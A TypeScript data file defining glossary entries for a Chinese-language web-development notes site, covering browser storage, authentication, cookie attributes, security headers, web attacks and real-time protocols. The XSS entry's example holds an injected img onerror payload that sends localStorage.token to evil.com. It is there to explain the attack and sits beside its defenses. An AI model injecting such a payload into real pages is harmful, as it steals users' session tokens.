// 名詞解釋資料
// - 筆記裡第一次出現的名詞會自動變成可以點的連結，點了會跳出解釋卡
// - 所有名詞也會列在 /glossary/ 頁面
// 新增名詞：照下面的格式加一筆就好
//   id      ：英文小寫 + -，當作網址錨點
//   term    ：顯示名稱
//   match   ：（選填）筆記裡要被自動偵測的寫法，預設就是 term；大小寫有差
//   full    ：（選填）英文全名
//   zh      ：（選填）中文名稱
//   group   ：分類（名詞解釋頁會依這個分組）
//   what    ：一兩句話說明它是什麼
//   uses    ：應用場景 / 用途
//   example ：（選填）一小段程式碼或範例
//   related ：（選填）相關名詞的 id
//   link    ：（選填）延伸閱讀的筆記路徑

export interface GlossaryTerm {
  id: string
  term: string
  match?: string[]
  full?: string
  zh?: string
  group: string
  what: string
  uses: string[]
  example?: string
  related?: string[]
  link?: string
}

const STORAGE = '/frontend/storage-and-cookie-security'

export const glossary: GlossaryTerm[] = [
  // ───────── 瀏覽器儲存 ─────────
  {
    id: 'cookie',
    term: 'Cookie',
    group: '瀏覽器儲存',
    zh: '小型文字資料',
    what: '伺服器透過 Set-Cookie 存在瀏覽器裡的小型字串（約 4KB），之後同網站的每個請求都會自動帶上它。',
    uses: [
      '保存登入狀態（放 Session ID 或 token）',
      '記住語系、同意 Cookie 橫幅之類的小設定',
      '配合 HttpOnly、Secure、SameSite 屬性提高安全性',
    ],
    example: 'Set-Cookie: __Host-sid=abc123; Path=/; Secure; HttpOnly; SameSite=Lax',
    related: ['httponly', 'samesite', 'session', 'csrf'],
    link: STORAGE,
  },
  {
    id: 'localstorage',
    term: 'localStorage',
    group: '瀏覽器儲存',
    what: '瀏覽器內建的 key-value 字串儲存，約 5–10MB，資料會永久保留，同網站的所有分頁共用。',
    uses: ['主題、語系等使用者偏好', 'Zustand persist 的預設儲存位置', '不能放 token：XSS 時 JS 讀得到'],
    example: "localStorage.setItem('theme', 'dark')\nlocalStorage.getItem('theme') // 'dark'",
    related: ['sessionstorage', 'indexeddb', 'xss'],
    link: STORAGE,
  },
  {
    id: 'sessionstorage',
    term: 'sessionStorage',
    group: '瀏覽器儲存',
    what: 'API 跟 localStorage 一樣，但關掉分頁資料就消失，而且每個分頁各自一份、互不共用。',
    uses: ['多步驟表單的暫存進度', 'OAuth 流程的 state、PKCE 的 code_verifier', '每個分頁各自獨立的狀態'],
    example: "sessionStorage.setItem('step', '2')",
    related: ['localstorage', 'oauth', 'pkce'],
    link: STORAGE,
  },
  {
    id: 'indexeddb',
    term: 'IndexedDB',
    group: '瀏覽器儲存',
    what: '瀏覽器內建的非同步資料庫，可以存大量結構化資料、Blob、檔案，支援索引查詢和交易。',
    uses: ['離線應用（PWA）的資料', '草稿、大量快取、圖片', '通常搭配 Dexie.js 或 idb 套件使用'],
    example: "import { set, get } from 'idb-keyval'\nawait set('draft', { title: '筆記' })",
    related: ['localstorage', 'zustand'],
    link: STORAGE,
  },

  // ───────── 狀態管理 ─────────
  {
    id: 'zustand',
    term: 'Zustand',
    group: '狀態管理',
    what: '輕量的 React 狀態管理庫，不需要 Provider，資料放在 JS 記憶體裡，重新整理就會消失。',
    uses: ['UI 狀態：彈窗開關、選取項目、篩選條件', '跨元件共用的前端狀態', '搭配 persist middleware 存到瀏覽器'],
    example: "const useStore = create((set) => ({\n  count: 0,\n  inc: () => set((s) => ({ count: s.count + 1 })),\n}))",
    related: ['persist', 'tanstack-query'],
    link: STORAGE,
  },
  {
    id: 'persist',
    term: 'persist',
    match: ['persist middleware', 'persist'],
    zh: 'Zustand 持久化 middleware',
    group: '狀態管理',
    what: 'Zustand 內建的 middleware，自動把 store 存到 localStorage（或其他儲存），重新整理後再讀回來。',
    uses: ['保留使用者偏好設定', '用 partialize 只存必要欄位', '用 version + migrate 處理資料結構改版'],
    example: "persist(storeFn, {\n  name: 'app-settings',\n  partialize: (s) => ({ theme: s.theme }),\n})",
    related: ['zustand', 'hydration', 'localstorage'],
    link: STORAGE,
  },
  {
    id: 'hydration',
    term: 'hydration',
    zh: '水合 / 讀回',
    group: '狀態管理',
    what: '把已存的資料或伺服器渲染的 HTML「接上」前端狀態的過程。persist 讀回 localStorage、SSR 頁面在瀏覽器接手都叫 hydration。',
    uses: ['persist 讀回資料完成後才顯示 UI', 'SSR 時伺服器和瀏覽器內容不一致會出現 hydration mismatch'],
    related: ['persist', 'ssr'],
  },
  {
    id: 'tanstack-query',
    term: 'TanStack Query',
    group: '狀態管理',
    what: '管理「伺服器資料」的套件（舊名 React Query），處理抓取、快取、重新抓取和同步。',
    uses: ['API 資料的快取與自動更新', '和 Zustand 分工：伺服器資料給它，UI 狀態給 Zustand'],
    example: "const { data } = useQuery({ queryKey: ['notes'], queryFn: fetchNotes })",
    related: ['zustand'],
  },
  {
    id: 'ssr',
    term: 'SSR',
    full: 'Server-Side Rendering',
    zh: '伺服器端渲染',
    group: '狀態管理',
    what: '在伺服器先把頁面渲染成 HTML 再送給瀏覽器，瀏覽器再接手變成可互動的頁面。',
    uses: ['Next.js、Nuxt 等框架', '加快首次載入、利於 SEO', '伺服器端沒有 localStorage，要注意 hydration'],
    related: ['hydration'],
  },

  // ───────── 登入與驗證 ─────────
  {
    id: 'session',
    term: 'Session',
    match: ['Session', 'Server Session'],
    zh: '工作階段',
    group: '登入與驗證',
    what: '伺服器端保存登入狀態的機制：伺服器記住「這個 ID 是誰」，瀏覽器只拿一個隨機的 Session ID（通常放在 Cookie）。',
    uses: [
      '一般網站、後台管理系統的登入',
      '要能「強制登出」或即時撤銷權限時（刪掉 Session 就失效）',
      'Session 資料常放在 Redis，多台伺服器共用',
    ],
    example: '登入 → 伺服器存 { sid: "abc", userId: 1 }\n     → Set-Cookie: __Host-sid=abc; HttpOnly; Secure\n之後的請求 → 帶上 sid → 伺服器查出是誰',
    related: ['jwt', 'cookie', 'redis', 'session-fixation'],
    link: STORAGE,
  },
  {
    id: 'jwt',
    term: 'JWT',
    full: 'JSON Web Token',
    group: '登入與驗證',
    what: '一種「自帶資料」的 token：把使用者資訊和簽章編碼在一起，伺服器只要驗證簽章就知道是誰，不用查資料庫。',
    uses: [
      '微服務、第三方 API、行動 App 的身分驗證',
      'access token（短效）＋ refresh token（長效）的組合',
      '注意：payload 只是 Base64，任何人都能解開看，不要放敏感資料',
      '注意：簽發後到過期前都有效，難以即時撤銷',
    ],
    example: 'header.payload.signature\neyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.xxxxx\n\n// 建議放在 HttpOnly Cookie，而不是 localStorage',
    related: ['session', 'cookie', 'httponly'],
    link: STORAGE,
  },
  {
    id: 'oauth',
    term: 'OAuth',
    group: '登入與驗證',
    what: '授權標準，讓使用者同意第三方 App 存取他在某服務的資料，而不用把密碼交出去。',
    uses: ['「用 Google / GitHub 登入」', '取得存取第三方 API 的 access token'],
    related: ['pkce', 'jwt'],
  },
  {
    id: 'pkce',
    term: 'PKCE',
    full: 'Proof Key for Code Exchange',
    group: '登入與驗證',
    what: 'OAuth 的安全擴充：前端先產生一組隨機的 code_verifier，換 token 時要能證明是同一個人發起的，防止授權碼被攔截後冒用。',
    uses: ['SPA、行動 App 的 OAuth 登入（沒有 client secret 的情境）', 'code_verifier 常暫存在 sessionStorage'],
    related: ['oauth', 'sessionstorage'],
  },
  {
    id: 'redis',
    term: 'Redis',
    group: '登入與驗證',
    what: '把資料放在記憶體裡的高速 key-value 資料庫。',
    uses: ['存放 Session，讓多台伺服器共用登入狀態', '快取、排行榜、限流計數'],
    related: ['session'],
  },
  {
    id: 'session-fixation',
    term: 'Session Fixation',
    zh: 'Session 固定攻擊',
    group: '資安攻擊',
    what: '攻擊者先讓受害者使用一個攻擊者已知的 Session ID，等受害者登入後，攻擊者就能用同一個 ID 冒充他。',
    uses: ['防禦：登入成功後一定要重新產生 Session ID'],
    related: ['session', 'cookie'],
    link: STORAGE,
  },

  // ───────── Cookie 屬性 ─────────
  {
    id: 'httponly',
    term: 'HttpOnly',
    group: 'Cookie 屬性',
    what: 'Cookie 屬性：設了之後 JS 的 document.cookie 讀不到這個 Cookie，只有瀏覽器送請求時會帶上。',
    uses: ['保護 Session ID / token 不被 XSS 偷走', '注意：防不了 XSS 本身，要搭配 CSP'],
    example: 'Set-Cookie: sid=abc; HttpOnly',
    related: ['xss', 'cookie', 'csp'],
    link: STORAGE,
  },
  {
    id: 'samesite',
    term: 'SameSite',
    group: 'Cookie 屬性',
    what: 'Cookie 屬性：控制跨站請求時要不要帶上 Cookie，有 Strict、Lax、None 三種值。',
    uses: ['Lax（預設）：一般網站首選，防大部分 CSRF', 'Strict：銀行、後台', 'None：第三方嵌入，必須加 Secure'],
    example: 'Set-Cookie: sid=abc; SameSite=Lax',
    related: ['csrf', 'cookie'],
    link: STORAGE,
  },

  // ───────── 資安攻擊 ─────────
  {
    id: 'xss',
    term: 'XSS',
    full: 'Cross-Site Scripting',
    zh: '跨站腳本攻擊',
    group: '資安攻擊',
    what: '攻擊者把惡意 JavaScript 注入你的網頁，在其他使用者的瀏覽器裡執行。',
    uses: [
      '可能偷走 localStorage 裡的 token、冒充使用者發請求',
      '防禦：輸出要跳脫、用 CSP 限制腳本來源、token 放 HttpOnly Cookie',
    ],
    example: '<!-- 留言內容沒跳脫就直接顯示 -->\n<img src=x onerror="fetch(\'https://evil.com?c=\'+localStorage.token)">',
    related: ['csp', 'httponly', 'localstorage'],
    link: STORAGE,
  },
  {
    id: 'csrf',
    term: 'CSRF',
    full: 'Cross-Site Request Forgery',
    zh: '跨站請求偽造',
    group: '資安攻擊',
    what: '使用者登入狀態下打開惡意網站，惡意網站偷偷對你的 API 發請求，瀏覽器會自動帶上 Cookie，於是請求被當成本人操作。',
    uses: ['防禦：SameSite Cookie', '防禦：CSRF Token、檢查 Origin 標頭', 'GET 請求不能改變資料'],
    related: ['samesite', 'cookie', 'cors'],
    link: STORAGE,
  },
  {
    id: 'clickjacking',
    term: 'Clickjacking',
    zh: '點擊劫持',
    group: '資安攻擊',
    what: '把你的網站用透明 iframe 嵌在惡意頁面上，誘導使用者在不知情下點到你網站的按鈕。',
    uses: ['防禦：CSP frame-ancestors \'none\' 或 X-Frame-Options: DENY'],
    related: ['csp'],
    link: STORAGE,
  },
  {
    id: 'mitm',
    term: '中間人攻擊',
    match: ['中間人攻擊', 'MITM'],
    full: 'Man-in-the-Middle',
    group: '資安攻擊',
    what: '攻擊者在使用者和伺服器之間攔截、竊聽或竄改傳輸的資料，通常發生在 HTTP 明文或不安全的 Wi-Fi。',
    uses: ['防禦：全站 HTTPS、HSTS、Cookie 加 Secure'],
    related: ['hsts'],
    link: STORAGE,
  },

  // ───────── 安全 Header ─────────
  {
    id: 'csp',
    term: 'CSP',
    full: 'Content Security Policy',
    zh: '內容安全政策',
    group: '安全 Header',
    what: '一個回應 Header，告訴瀏覽器這個頁面只能載入、執行哪些來源的腳本和資源。',
    uses: ['從源頭阻止 XSS：被注入的腳本不在白名單就不會執行', '用 nonce 允許特定 inline script', 'frame-ancestors 防 Clickjacking'],
    example: "Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-abc123'; object-src 'none'",
    related: ['xss', 'nonce', 'clickjacking'],
    link: STORAGE,
  },
  {
    id: 'hsts',
    term: 'HSTS',
    full: 'HTTP Strict Transport Security',
    group: '安全 Header',
    what: '一個回應 Header，讓瀏覽器記住「這個網站只能用 HTTPS 連線」，之後自動把 http 升級成 https。',
    uses: ['防 SSL Stripping 和中間人攻擊', '讓 Cookie 的 Secure 屬性真正發揮作用'],
    example: 'Strict-Transport-Security: max-age=31536000; includeSubDomains; preload',
    related: ['mitm'],
    link: STORAGE,
  },
  {
    id: 'cors',
    term: 'CORS',
    full: 'Cross-Origin Resource Sharing',
    zh: '跨來源資源共用',
    group: '安全 Header',
    what: '瀏覽器的規則：網頁要呼叫不同來源（網域、port、協定不同）的 API 時，對方伺服器要用 Header 明確允許。',
    uses: [
      '前後端分開部署時一定會遇到',
      '要帶 Cookie 時，Allow-Origin 不能用 *，要用白名單',
      '非簡單請求會先送一個 OPTIONS 預檢請求',
    ],
    example: 'Access-Control-Allow-Origin: https://app.example.com\nAccess-Control-Allow-Credentials: true',
    related: ['same-origin', 'preflight', 'csrf'],
  },
  {
    id: 'same-origin',
    term: '同源',
    match: ['同源', 'same-origin'],
    full: 'Same-Origin',
    group: '安全 Header',
    what: '協定、網域、port 三者都相同才叫同源。和 same-site（只看主網域）不一樣：a.example.com 和 b.example.com 是 same-site 但不同源。',
    uses: ['瀏覽器同源政策的基礎', '判斷要不要 CORS、SameSite 會不會擋'],
    related: ['cors', 'samesite'],
  },
  {
    id: 'preflight',
    term: '預檢',
    match: ['預檢', 'preflight'],
    zh: 'Preflight 請求',
    group: '安全 Header',
    what: '跨來源的「非簡單請求」（例如帶自訂 Header、PUT/DELETE、JSON）送出前，瀏覽器會先送一個 OPTIONS 請求問伺服器准不准。',
    uses: ['用 Access-Control-Max-Age 快取預檢結果，減少請求數'],
    related: ['cors'],
  },
  {
    id: 'nonce',
    term: 'nonce',
    group: '安全 Header',
    what: '「只用一次的隨機值」。在 CSP 裡，每次請求產生一組新的 nonce，只有帶著它的 <script> 才能執行。',
    uses: ['允許自己的 inline script，同時擋掉被注入的腳本'],
    example: "Content-Security-Policy: script-src 'nonce-r4nd0m'\n<script nonce=\"r4nd0m\">...</script>",
    related: ['csp'],
  },

  // ───────── 工具 ─────────
  {
    id: 'vitepress',
    term: 'VitePress',
    group: '工具',
    what: '用 Markdown 寫內容的靜態網站產生器，Vue 團隊開發，這個筆記網站就是用它做的。',
    uses: ['技術文件、部落格、筆記網站', '內建全文搜尋、深色模式'],
    related: ['github-actions', 'frontmatter'],
    link: '/tools/writing-notes',
  },
  {
    id: 'frontmatter',
    term: 'frontmatter',
    group: '工具',
    what: 'Markdown 檔案開頭用 --- 包起來的 YAML 設定區，用來寫標題、日期、標籤等資料。',
    uses: ['這個網站用它設定 title、date、tags、summary、decide'],
    example: '---\ntitle: 筆記標題\ndate: 2026-12-14\ntags: [react]\n---',
    related: ['vitepress'],
    link: '/tools/writing-notes',
  },
  {
    id: 'markdown-it',
    term: 'markdown-it',
    group: '工具',
    what: '把 Markdown 轉成 HTML 的 JavaScript 解析器，VitePress 內部就是用它，可以寫外掛改寫解析結果。',
    uses: ['自訂語法、自動加連結（這個網站的名詞解釋就是用它做的）', 'core rule 會在 parse 和 parseInline 都執行，要注意 inlineMode'],
    example: "md.core.ruler.push('my-rule', (state) => {\n  if (state.inlineMode) return\n  // 改寫 state.tokens\n})",
    related: ['vitepress'],
  },
  {
    id: 'github-pages',
    term: 'GitHub Pages',
    group: '工具',
    what: 'GitHub 提供的免費靜態網站託管，把 repo 裡建置好的網站發布到 帳號.github.io。',
    uses: ['個人網站、筆記、專案文件', '用 GitHub Actions 建置部署時，Pages 來源要設成 GitHub Actions'],
    related: ['github-actions', 'vitepress'],
  },
  {
    id: 'github-actions',
    term: 'GitHub Actions',
    group: '工具',
    what: 'GitHub 內建的自動化流程（CI/CD），push 程式碼後自動執行建置、測試、部署。',
    uses: ['這個網站 push 到 main 後自動建置並部署到 GitHub Pages'],
    related: ['vitepress'],
  },
  // ───────── 即時通訊 ─────────
  {
    id: 'sse',
    term: 'SSE',
    full: 'Server-Sent Events',
    group: '即時通訊',
    what: '伺服器用一條長連線持續往前端推文字資料的技術，單向（伺服器 → 前端），基於一般 HTTP。',
    uses: [
      '即時通知、進度條、看盤',
      '瀏覽器用 EventSource 接收，斷線會自動重連',
      '回應必須是 text/event-stream，每筆以 data: 開頭、兩個換行結尾',
    ],
    example: 'data: {"status": "completed"}\n\n',
    related: ['websocket', 'eventsource', 'exponential-backoff'],
    link: '/frontend/realtime-sse-websocket-mqtt-grpc',
  },
  {
    id: 'eventsource',
    term: 'EventSource',
    group: '即時通訊',
    what: '瀏覽器內建的 SSE 客戶端 API。用 readyState 區分連線中、已連線與已關閉。',
    uses: [
      'new EventSource(url) 建立連線',
      'CLOSED 才需要自己重連',
      '元件卸載時要呼叫 close()',
    ],
    example: 'const es = new EventSource(\'/api/events\')\nes.onmessage = (e) => console.log(e.data)',
    related: ['sse'],
    link: '/frontend/realtime-sse-websocket-mqtt-grpc',
  },
  {
    id: 'websocket',
    term: 'WebSocket',
    group: '即時通訊',
    what: '先用 HTTP 升級，之後在 TCP 上直接傳資料訊框的雙向長連線，沒有 HTTP 標頭，可傳文字或二進位。',
    uses: [
      '聊天室、線上協作、遊戲',
      '雙向即時互動',
      '需要 Nginx 設定 Upgrade 才能通過代理',
    ],
    related: ['sse', 'mqtt'],
    link: '/frontend/realtime-sse-websocket-mqtt-grpc',
  },
  {
    id: 'mqtt',
    term: 'MQTT',
    full: 'Message Queuing Telemetry Transport',
    group: '即時通訊',
    what: '輕量的發布／訂閱協定，標頭只有 2～4 bytes。客戶端訂閱主題，由 Broker 推播。',
    uses: [
      'IoT 裝置、感測器、列印機',
      '用 Topic 分層，例如 store1/printer01/jobs',
      '用 ACL 控制誰能發布、訂閱',
    ],
    related: ['mqtt-broker', 'qos', 'websocket'],
    link: '/frontend/realtime-sse-websocket-mqtt-grpc',
  },
  {
    id: 'mqtt-broker',
    term: 'Broker',
    match: ['Broker'],
    group: '即時通訊',
    what: 'MQTT 的中介伺服器：負責認證、檢查 ACL、接收發布者的訊息並轉送給訂閱者。',
    uses: [
      'Mosquitto、EMQX 等',
      '建議用 TLS（8883）',
      '發布者與訂閱者不需要認識彼此',
    ],
    related: ['mqtt'],
    link: '/frontend/realtime-sse-websocket-mqtt-grpc',
  },
  {
    id: 'qos',
    term: 'QoS',
    full: 'Quality of Service',
    group: '即時通訊',
    what: 'MQTT 的訊息傳遞保證等級：0 最多一次、1 至少一次（可能重複）、2 剛好一次。',
    uses: [
      '0 速度最快但可能遺失',
      '1 最常用，接收端要去重',
      '2 最可靠也最慢',
    ],
    related: ['mqtt'],
    link: '/frontend/realtime-sse-websocket-mqtt-grpc',
  },
  {
    id: 'rpc',
    term: 'RPC',
    full: 'Remote Procedure Call',
    group: '即時通訊',
    what: '遠端程序呼叫：像呼叫本地函式一樣呼叫另一台機器上的功能。JSON-RPC 以 HTTP POST 傳送，並用 id 對應請求與回應。',
    uses: [
      '一般的 API 呼叫',
      '回應包含呼叫 ID',
      'gRPC 是它的高效能版本',
    ],
    example: '{ "jsonrpc": "2.0", "result": {}, "id": "request_cmd_001" }',
    related: ['grpc'],
    link: '/frontend/realtime-sse-websocket-mqtt-grpc',
  },
  {
    id: 'grpc',
    term: 'gRPC',
    group: '即時通訊',
    what: 'Google 開發的 RPC 框架，基於 HTTP/2，用 Protocol Buffers 把資料壓成二進位，支援串流。',
    uses: [
      '微服務之間的通訊',
      '需要高效能、低延遲',
      '瀏覽器直接使用需要 gRPC-Web',
    ],
    related: ['protobuf', 'rpc'],
    link: '/frontend/realtime-sse-websocket-mqtt-grpc',
  },
  {
    id: 'protobuf',
    term: 'Protocol Buffers',
    group: '即時通訊',
    what: 'Google 的二進位序列化格式。先用 .proto 檔定義結構，再自動產生各語言的程式碼，體積比 JSON 小很多。',
    uses: [
      'gRPC 的預設格式',
      '人眼讀不懂，需要定義檔',
      '欄位編號不能亂改',
    ],
    example: 'message UserResponse {\n  int32 user_id = 1;\n  string name = 2;\n}',
    related: ['grpc'],
    link: '/frontend/realtime-sse-websocket-mqtt-grpc',
  },
  {
    id: 'exponential-backoff',
    term: '指數退避',
    match: ['指數退避', 'Exponential Backoff'],
    full: 'Exponential Backoff',
    group: '即時通訊',
    what: '重連失敗時，等待時間逐次加倍（1、2、4、8…秒）並設上限，避免大量客戶端同時重連把伺服器打爆。',
    uses: [
      'SSE、WebSocket 斷線重連',
      'API 重試',
      '通常再加一點隨機值（jitter）',
    ],
    example: 'const delay = Math.min(1000 * 2 ** attempt, 30000)',
    related: ['sse'],
    link: '/frontend/realtime-sse-websocket-mqtt-grpc',
  },
]

export const glossaryById: Record<string, GlossaryTerm> = Object.fromEntries(glossary.map((g) => [g.id, g]))
